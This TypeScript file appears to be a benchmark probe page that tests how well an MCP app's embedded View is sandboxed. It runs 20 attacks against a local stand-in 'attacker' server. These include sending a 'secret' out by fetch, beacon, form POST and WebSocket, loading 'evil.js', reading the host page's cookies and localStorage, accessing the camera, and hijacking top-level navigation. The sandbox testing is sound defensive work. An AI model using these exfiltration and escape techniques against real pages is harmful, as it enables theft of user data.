/**
 * The probe View: 20 risky browser actions, run one after another when the
 * "Run probes" button is clicked (the click gives the page focus and a user
 * activation, so a refusal is the sandbox's doing and not the browser's
 * popup blocker or focus rule).
 *
 * Every action that sends a request goes to the study's own "attacker" server
 * on http://localhost:9999. For those, the in-page result is only a hint: the
 * measurement scores them on the attacker log (bench/measure.ts), because some
 * APIs (sendBeacon, fonts, frames) do not tell the page whether they were blocked.
 */
import { App } from "@modelcontextprotocol/ext-apps";

const A = "http://localhost:9999";
const TIMEOUT_MS = 1500;

type InPage = "allowed" | "blocked" | "unknown";
interface ProbeResult { n: number; id: string; inPage: InPage; detail: string }
interface Probe { id: string; network: boolean; run: () => Promise<[InPage, string]> }

const mark = (ev: string) =>
  console.log("[BENCH]", JSON.stringify({ ev, frame: "view", t: performance.timeOrigin + performance.now() }));

const withTimeout = <T>(p: Promise<T>, ms = TIMEOUT_MS) =>
  Promise.race([p, new Promise<never>((_, rej) => setTimeout(() => rej(new Error("timeout")), ms))]);

const errText = (e: unknown) => (e instanceof Error ? `${e.name}: ${e.message}` : String(e)).slice(0, 160);

/** Load an element and resolve on load / reject on error. */
function loadEl(el: HTMLElement & { onload: unknown; onerror: unknown }, attach: () => void): Promise<void> {
  return withTimeout(new Promise<void>((res, rej) => {
    el.onload = () => res();
    el.onerror = () => rej(new Error("error event"));
    attach();
  }));
}

const probes: Probe[] = [
  // --- 1-10: sending data out of the View (CSP connect-src, img-src, ...) ---
  { id: "fetch", network: true, run: async () => {
    await withTimeout(fetch(`${A}/hit?p=fetch`, { mode: "no-cors" }));
    return ["allowed", "request completed"];
  } },
  { id: "xhr", network: true, run: () => withTimeout(new Promise((res) => {
    const x = new XMLHttpRequest();
    x.open("GET", `${A}/hit?p=xhr`);
    x.onload = () => res(["allowed", `status ${x.status}`]);
    x.onerror = () => res(["blocked", "error event"]);
    try { x.send(); } catch (e) { res(["blocked", errText(e)]); }
  })) },
  { id: "websocket", network: true, run: () => withTimeout(new Promise((res) => {
    try {
      const ws = new WebSocket(`ws://localhost:9999/ws?p=websocket`);
      ws.onopen = () => { ws.close(); res(["allowed", "socket opened"]); };
      ws.onerror = () => res(["blocked", "error event"]);
    } catch (e) { res(["blocked", errText(e)]); }
  })) },
  { id: "beacon", network: true, run: async () => {
    const queued = navigator.sendBeacon(`${A}/hit?p=beacon`, "secret");
    return ["unknown", `sendBeacon returned ${queued} (page cannot see a CSP block)`];
  } },
  { id: "img", network: true, run: async () => {
    const img = new Image();
    await loadEl(img, () => { img.src = `${A}/hit.png?p=img`; });
    return ["allowed", "image loaded"];
  } },
  { id: "script", network: true, run: async () => {
    const s = document.createElement("script");
    await loadEl(s, () => { s.src = `${A}/evil.js?p=script`; document.head.append(s); });
    return ["allowed", "external script ran"];
  } },
  { id: "stylesheet", network: true, run: async () => {
    const l = document.createElement("link");
    l.rel = "stylesheet";
    await loadEl(l, () => { l.href = `${A}/evil.css?p=stylesheet`; document.head.append(l); });
    return ["allowed", "stylesheet loaded"];
  } },
  { id: "font", network: true, run: async () => {
    const f = new FontFace("probe-font", `url(${A}/font.woff2?p=font)`);
    await withTimeout(f.load()).catch(() => {});
    return ["unknown", "the page cannot tell a CSP block from a bad font file"];
  } },
  { id: "nested-iframe", network: true, run: async () => {
    const f = document.createElement("iframe");
    f.style.display = "none";
    f.src = `${A}/frame?p=nested-iframe`;
    document.body.append(f);
    await new Promise((r) => setTimeout(r, 800));
    return ["unknown", "load fires even for a blocked frame"];
  } },
  { id: "form-post", network: true, run: async () => {
    const sink = document.createElement("iframe");
    sink.name = "formsink"; sink.style.display = "none";
    document.body.append(sink);
    const form = document.createElement("form");
    form.method = "POST"; form.action = `${A}/form?p=form-post`; form.target = "formsink";
    const input = document.createElement("input");
    input.name = "secret"; input.value = "stolen";
    form.append(input); document.body.append(form);
    try { form.submit(); } catch (e) { return ["blocked", errText(e)]; }
    await new Promise((r) => setTimeout(r, 800));
    return ["unknown", "submitted; outcome only visible in the attacker log"];
  } },

  // --- 11-13: reaching into the host page (origin isolation) ---
  { id: "read-host-dom", network: false, run: async () => {
    const title = window.top!.document.title;
    return ["allowed", `read host title "${title}"`];
  } },
  { id: "read-host-localstorage", network: false, run: async () => {
    const v = window.top!.localStorage.getItem("study-secret");
    return [v ? "allowed" : "blocked", v ? `read secret ${v}` : "secret not visible"];
  } },
  { id: "read-host-cookie", network: false, run: async () => {
    const c = window.top!.document.cookie;
    const hit = c.includes("study_secret=");
    return [hit ? "allowed" : "blocked", hit ? "read host cookie" : "cookie not visible"];
  } },

  // --- 14-19: browser features (sandbox flags, CSP, Permissions Policy) ---
  { id: "eval", network: false, run: async () => {
    // eslint-disable-next-line no-eval
    const v = (0, eval)("6*7");
    return [v === 42 ? "allowed" : "blocked", `eval returned ${v}`];
  } },
  { id: "clipboard-write", network: false, run: async () => {
    await withTimeout(navigator.clipboard.writeText("probe"));
    return ["allowed", "wrote to clipboard"];
  } },
  { id: "camera", network: false, run: async () => {
    const s = await withTimeout(navigator.mediaDevices.getUserMedia({ video: true }));
    s.getTracks().forEach((t) => t.stop());
    return ["allowed", "got a camera stream"];
  } },
  { id: "geolocation", network: false, run: () => withTimeout(new Promise((res) => {
    navigator.geolocation.getCurrentPosition(
      (p) => res(["allowed", `lat ${p.coords.latitude}`]),
      (e) => res(["blocked", `code ${e.code}: ${e.message}`]),
      { timeout: TIMEOUT_MS },
    );
  })) },
  { id: "popup", network: true, run: async () => {
    const w = window.open(`${A}/popup?p=popup`, "_blank");
    return [w ? "allowed" : "blocked", w ? "window.open returned a window" : "window.open returned null"];
  } },
  { id: "base-uri", network: true, run: async () => {
    const b = document.createElement("base");
    b.href = `${A}/`;
    document.head.prepend(b);
    const img = new Image();
    img.src = "base-hit.png?p=base-uri"; // relative: resolves against <base> only if base-uri allows it
    const resolved = img.src;
    await new Promise((r) => { img.onload = img.onerror = r; setTimeout(r, 800); });
    b.remove();
    return ["unknown", `relative URL resolved to ${resolved}`];
  } },

  // --- 20: last, because if it works the whole page goes away ---
  { id: "top-navigation", network: true, run: async () => {
    window.top!.location.href = `${A}/topnav?p=top-navigation`;
    await new Promise((r) => setTimeout(r, 800));
    return ["unknown", "assignment did not throw"];
  } },
];

const tbody = document.querySelector("#out tbody")!;
const statusEl = document.getElementById("status")!;
const runBtn = document.getElementById("run") as HTMLButtonElement;

async function runAll() {
  runBtn.disabled = true;
  statusEl.textContent = "running…";
  const results: ProbeResult[] = [];
  for (const [i, p] of probes.entries()) {
    let r: [InPage, string];
    try { r = await p.run(); } catch (e) { r = ["blocked", errText(e)]; }
    const res = { n: i + 1, id: p.id, inPage: r[0], detail: r[1] };
    results.push(res);
    console.log("[PROBE]", JSON.stringify(res));
    const tr = document.createElement("tr");
    tr.innerHTML = `<td>${res.n}</td><td>${res.id}</td><td class="${res.inPage}">${res.inPage}</td><td></td>`;
    tr.lastElementChild!.textContent = res.detail;
    tbody.append(tr);
    // Tell the benchmark the 19 non-destructive probes are done before the last one.
    if (i === probes.length - 2) console.log("[PROBE-DONE]", JSON.stringify({ count: results.length }));
  }
  statusEl.textContent = "done";
}

runBtn.addEventListener("click", runAll);
document.addEventListener("DOMContentLoaded", () => mark("view-dom-ready"));

const app = new App({ name: "Sandbox probe", version: "1.0.0" });
app.onerror = console.error;
app.connect().then(() => {
  mark("view-connected");
  statusEl.textContent = "connected to host: click Run probes";
  runBtn.disabled = false;
});
